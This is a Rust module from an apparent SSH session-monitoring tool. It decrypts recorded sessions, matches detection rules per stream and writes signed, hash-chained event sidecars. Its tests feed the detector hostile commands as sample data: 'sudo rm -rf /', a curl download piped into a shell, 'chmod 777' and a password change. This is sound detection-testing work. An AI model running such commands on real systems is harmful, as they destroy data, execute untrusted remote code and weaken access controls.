//! Per-session orchestration: decrypt → match → emit journald + write events sidecar.

#![allow(dead_code)]

use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use crate::chain::{self, ChainLock, ChainPaths};
use crate::config::Config;
use crate::decrypt::iterate_records;
use crate::error::SentinelError;
use crate::events::{EVENTS_VERSION, EventRecord, EventsSidecar};
use crate::journal::{self, MatchEvent};
use crate::rules::{Match, RuleSet, SessionMatcher};
use crate::signing::KeyPair;

pub struct AnalysisContext<'a> {
    pub cfg: &'a Config,
    pub rules: &'a RuleSet,
    pub age_identity: &'a str,
    pub signing: &'a KeyPair,
    pub emit_journal: bool,
}

pub struct ManifestHeader {
    pub session_id: String,
    pub user: String,
    pub host: String,
    pub part: u32,
}

pub fn analyze_recording(
    ctx: &AnalysisContext,
    recording_path: &Path,
    manifest: &ManifestHeader,
    force: bool,
) -> Result<PathBuf, SentinelError> {
    let sidecar_path = sidecar_path_for(recording_path);
    if sidecar_path.exists() && !force {
        return Err(SentinelError::Events(format!(
            "events sidecar already exists at {} (use --force to overwrite)",
            sidecar_path.display()
        )));
    }

    // One matcher per stream, never one shared. On an interactive PTY each
    // keystroke is an `in` record immediately followed by the tty's echo as an
    // `out` record, so a single rolling buffer reads `ssuuddoo  llss` and
    // `\bsudo\s+` never matches: turning record_input on would blind content
    // detection instead of widening it.
    //
    // Sessions without a terminal (header "mode": "pipe") add `err`, the
    // command's stderr, scanned like `out`. Nothing echoes their command, so
    // it comes from the header's ssh_original_command and from `in`. No rule
    // is terminal-only, so nothing is skipped for them.
    //
    // ponytail: one matcher per stream means one cooldown map per stream, so
    // an echoed command is reported once per stream. Sharing one cooldown and
    // tagging each event with its stream needs an events-sidecar schema bump;
    // do it then.
    let new_matcher = || {
        SessionMatcher::new(
            ctx.rules,
            ctx.cfg.cooldown.per_rule_per_session_seconds,
            ctx.cfg.context.before_chars,
            ctx.cfg.context.after_chars,
        )
    };
    let mut out_matcher = new_matcher();
    let mut err_matcher = new_matcher();
    let mut in_matcher = new_matcher();

    let mut events: Vec<EventRecord> = Vec::new();
    let mut record = |hits: Vec<Match>| {
        for h in hits {
            if ctx.emit_journal {
                journal::emit_match(&MatchEvent {
                    rule_id: &h.rule_id,
                    severity: &h.severity,
                    category: &h.category,
                    session_id: &manifest.session_id,
                    part: manifest.part,
                    user: &manifest.user,
                    host: &manifest.host,
                    t: h.session_time,
                    matched_text: &h.matched_text,
                });
            }
            events.push(EventRecord {
                t: h.session_time,
                rule_id: h.rule_id,
                severity: h.severity,
                category: h.category,
                description: h.description,
                matched_text: h.matched_text,
                context: h.context,
            });
        }
    };

    iterate_records(recording_path, ctx.age_identity, |rec| {
        let matcher = match rec.kind.as_str() {
            "out" => &mut out_matcher,
            "err" => &mut err_matcher,
            "in" => &mut in_matcher,
            // Every mode, every part: `ssh -t host cmd` gets a PTY and does
            // not echo its command either.
            "header" => {
                if let Some(cmd) = rec.raw["ssh_original_command"].as_str() {
                    record(new_matcher().feed(0.0, cmd));
                }
                return Ok(());
            }
            _ => return Ok(()),
        };
        if let Some(ref text) = rec.data {
            record(matcher.feed(rec.t, text));
        }
        Ok(())
    })?;

    let chain_paths = ChainPaths::new(ctx.cfg.chain.head_path.clone());
    let _lock = ChainLock::acquire(&chain_paths)?;
    let prev = chain::read_head(&chain_paths)?;

    let now_unix = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs_f64())
        .unwrap_or(0.0);

    let mut sidecar = EventsSidecar {
        v: EVENTS_VERSION.into(),
        session_id: manifest.session_id.clone(),
        part: manifest.part,
        sentinel_version: env!("CARGO_PKG_VERSION").into(),
        sentinel_commit: option_env!("EPITROPOS_SENTINEL_GIT_COMMIT")
            .unwrap_or("unknown")
            .into(),
        rules_file_sha256: ctx.rules.source_sha256.clone(),
        analyzed_at: now_unix,
        events,
        prev_events_hash: prev,
        this_events_hash: String::new(),
        key_id: String::new(),
        signature: String::new(),
    };
    sidecar.sign(ctx.signing)?;
    sidecar.write_to(&sidecar_path)?;

    chain::write_head(&chain_paths, &sidecar.this_events_hash)?;

    Ok(sidecar_path)
}

pub fn sidecar_path_for(recording: &Path) -> PathBuf {
    let mut s = recording.as_os_str().to_os_string();
    s.push(".events.json");
    PathBuf::from(s)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::events::EventsSidecar;
    use std::io::Write;
    use tempfile::tempdir;

    /// Test-local base64 (events.rs has the production copy; the matching
    /// decoder is decrypt.rs::decode_base64).
    fn b64(bytes: &[u8]) -> String {
        const ALPH: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let b1 = *chunk.get(1).unwrap_or(&0);
            let b2 = *chunk.get(2).unwrap_or(&0);
            let n = u32::from_be_bytes([0, chunk[0], b1, b2]);
            for i in 0..4 {
                if i <= chunk.len() {
                    out.push(ALPH[((n >> (18 - 6 * i)) & 63) as usize] as char);
                } else {
                    out.push('=');
                }
            }
        }
        out
    }

    fn rec(kind: &str, t: f64, text: &str) -> String {
        serde_json::json!({"kind": kind, "t": t, "b": b64(text.as_bytes())}).to_string()
    }

    /// The header the proxy wrote before pipe mode existed: no "mode" key.
    const PTY_HEADER: &str = r#"{"kind":"header","v":"katagrapho-v1","session_id":"s1","user":"u","host":"h","boot_id":"b","part":0,"started":1.0,"cols":80,"rows":24,"shell":"/bin/sh","ssh_original_command":null}"#;

    /// Encrypt `lines` as a kgv1 recording, analyze it with `rules_toml` and
    /// return the events from the signed sidecar.
    fn analyze(lines: &[String], rules_toml: &str) -> Vec<EventRecord> {
        let dir = tempdir().unwrap();
        let identity = age::x25519::Identity::generate();
        use age::secrecy::ExposeSecret;
        let identity_str = identity.to_string().expose_secret().to_string();

        let recipient = identity.to_public();
        let enc =
            age::Encryptor::with_recipients(std::iter::once(&recipient as &dyn age::Recipient))
                .unwrap();
        let mut buf = Vec::new();
        let mut w = enc.wrap_output(&mut buf).unwrap();
        for l in lines {
            writeln!(w, "{l}").unwrap();
        }
        w.finish().unwrap();
        let recording = dir.path().join("s1.part0.kgv1.age");
        std::fs::write(&recording, buf).unwrap();

        let rules_path = dir.path().join("rules.toml");
        std::fs::write(&rules_path, rules_toml).unwrap();
        let rules = RuleSet::load(&rules_path).unwrap();
        let signing = KeyPair::generate_to(
            &dir.path().join("signing.key"),
            &dir.path().join("signing.pub"),
        )
        .unwrap();

        let mut cfg = Config::default();
        cfg.storage.dir = dir.path().to_path_buf();
        cfg.chain.head_path = dir.path().join("head.hash");
        let ctx = AnalysisContext {
            cfg: &cfg,
            rules: &rules,
            age_identity: &identity_str,
            signing: &signing,
            emit_journal: false,
        };
        let header = ManifestHeader {
            session_id: "s1".into(),
            user: "u".into(),
            host: "h".into(),
            part: 0,
        };

        let out = analyze_recording(&ctx, &recording, &header, false).unwrap();
        let sc = EventsSidecar::load_from(&out).unwrap();
        sc.verify(&signing.public_bytes()).unwrap();
        sc.events
    }

    /// An interactive PTY interleaves each keystroke with its echo. Both
    /// streams must stay readable: one shared buffer would spell `ssuuddoo`.
    #[test]
    fn echoed_typing_still_matches_when_input_is_recorded() {
        let mut lines = vec![PTY_HEADER.to_string()];
        for (i, ch) in "sudo rm -rf /".chars().enumerate() {
            let t = i as f64 * 0.1;
            lines.push(rec("in", t, &ch.to_string()));
            lines.push(rec("out", t, &ch.to_string()));
        }
        let events = analyze(
            &lines,
            "[[rules]]\nid = \"sudo\"\nseverity = \"high\"\ncategory = \"privilege\"\n\
             description = \"sudo\"\npatterns = [\"\\\\bsudo\\\\s+\"]\n",
        );
        let hit = events
            .iter()
            .find(|e| e.rule_id == "sudo")
            .unwrap_or_else(|| panic!("no sudo event in {events:?}"));
        assert_eq!(hit.matched_text, "sudo ");
    }

    fn ids_and_times(events: &[EventRecord]) -> Vec<(&str, f64)> {
        let mut v: Vec<(&str, f64)> = events.iter().map(|e| (e.rule_id.as_str(), e.t)).collect();
        v.sort_by(|a, b| a.1.total_cmp(&b.1));
        v
    }

    /// `ssh host 'curl ... | sh'` with a script on stdin, traced by `sh -x`
    /// onto stderr: the command comes from the header, the rest from in/err.
    /// The trace line arrives in two reads around a stdout one; a buffer
    /// shared with `out` would read `chmod 7ok`.
    #[test]
    fn pipe_session_scans_command_stdin_and_stderr() {
        let header = serde_json::json!({
            "kind": "header", "v": "katagrapho-v1", "mode": "pipe",
            "session_id": "s1", "user": "u", "host": "h", "boot_id": "b",
            "part": 0, "started": 1.0, "cols": 0, "rows": 0, "shell": "/bin/sh",
            "ssh_original_command": "curl -s http://x/y.sh | sh -x",
        });
        let lines = [
            header.to_string(),
            rec("in", 0.1, "passwd bob\n"),
            rec("err", 0.2, "+ chmod 7"),
            rec("out", 0.2, "ok\n"),
            rec("err", 0.3, "77 /srv/x\n"),
            r#"{"kind":"end","t":0.4,"reason":"eof","exit_code":0}"#.to_string(),
        ];
        let events = analyze(&lines, include_str!("../default-rules.toml"));
        assert_eq!(
            ids_and_times(&events),
            [
                ("download_to_shell", 0.0),
                ("account_change", 0.1),
                ("permission_weakening", 0.3),
            ]
        );
        assert_eq!(events[0].context, "curl -s http://x/y.sh | sh -x");
    }

    /// No "mode" means a PTY session. `ssh -t host sudo -i` does not echo its
    /// command, so the header's is scanned here too.
    #[test]
    fn pty_session_without_mode_scans_command_and_output() {
        let mut header: serde_json::Value = serde_json::from_str(PTY_HEADER).unwrap();
        header["ssh_original_command"] = "sudo -i".into();
        let lines = [
            header.to_string(),
            rec("out", 0.2, "$ chmod 777 /srv/x\r\n"),
            r#"{"kind":"resize","t":0.3,"cols":100,"rows":30}"#.to_string(),
        ];
        let events = analyze(&lines, include_str!("../default-rules.toml"));
        assert_eq!(
            ids_and_times(&events),
            [("priv_esc_sudo_su", 0.0), ("permission_weakening", 0.2)]
        );
    }
}
